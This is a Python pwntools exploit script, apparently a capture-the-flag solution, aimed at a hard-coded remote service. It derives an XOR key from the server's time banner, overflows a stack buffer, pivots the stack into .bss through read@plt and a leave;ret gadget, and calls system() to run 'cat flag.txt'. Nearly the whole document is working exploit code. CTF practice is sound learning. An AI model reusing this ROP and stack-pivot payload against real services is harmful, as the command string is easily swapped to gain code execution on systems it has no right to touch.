from pwn import *
from datetime import datetime, timezone

HOST = "143.198.163.4"
PORT = 3000

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

OFFSET = 68
READ_SIZE = 0xA0

READ_PLT   = 0x08049040
SYSTEM_PLT = 0x080490B0
LEAVE_RET  = 0x0804935D

# Writable memory in .bss
STAGE2_BUF = 0x0804C200
CMD_ADDR   = STAGE2_BUF + 0x20

def encode_payload(data: bytes, start_key: int) -> bytes:
    buf = bytearray(data)
    key = start_key & 0xffffffff

    for off in range(0, len(buf), 4):
        kb = p32(key)
        n = min(4, len(buf) - off)
        for i in range(n):
            buf[off + i] ^= kb[i]
        key = (key + 1) & 0xffffffff

    return bytes(buf)

def parse_epoch_from_banner(banner: str) -> int:
    for line in banner.splitlines():
        if "Currently the time is:" in line:
            timestr = line.split("Currently the time is: ", 1)[1].strip()
            dt = datetime.strptime(timestr, "%a %b %d %H:%M:%S %Y").replace(tzinfo=timezone.utc)
            return int(dt.timestamp())
    raise ValueError("Could not parse time line")

def build_stage2() -> bytes:
    cmd = b"cat flag.txt; exit\x00"

    stage2  = p32(0x41414141)      # new EBP after pivot
    stage2 += p32(SYSTEM_PLT)      # ret target after leave; ret
    stage2 += p32(0x42424242)      # fake return after system
    stage2 += p32(CMD_ADDR)        # argument to system()
    stage2  = stage2.ljust(0x20, b"\x00")
    stage2 += cmd

    return stage2

def build_stage1(epoch_key: int, stage2_len: int) -> bytes:
    # Overwrite:
    # saved EBP = STAGE2_BUF
    # saved RET = read@plt
    # fake return from read = leave; ret
    # read(0, STAGE2_BUF, stage2_len)
    stage1  = b"A" * 64
    stage1 += p32(STAGE2_BUF)      # saved EBP
    stage1 += p32(READ_PLT)        # saved RET -> read@plt
    stage1 += p32(LEAVE_RET)       # read returns here
    stage1 += p32(0)               # fd = stdin
    stage1 += p32(STAGE2_BUF)      # buf
    stage1 += p32(stage2_len)      # count

    stage1 = stage1.ljust(READ_SIZE, b"B")
    return encode_payload(stage1, epoch_key)

def main():
    io = remote(HOST, PORT)

    banner = io.recvuntil(b"2026\n", timeout=5).decode(errors="ignore")
    print(banner, end="")

    epoch_key = parse_epoch_from_banner(banner)

    stage2 = build_stage2()
    stage1 = build_stage1(epoch_key, len(stage2))

    # One send:
    # first 0xa0 bytes -> vulnerable read()
    # remaining bytes -> our ROP read() into .bss
    io.send(stage1 + stage2)

    out = io.recvall(timeout=5).decode(errors="ignore")
    print(out)

    io.close()

if __name__ == "__main__":
    main()
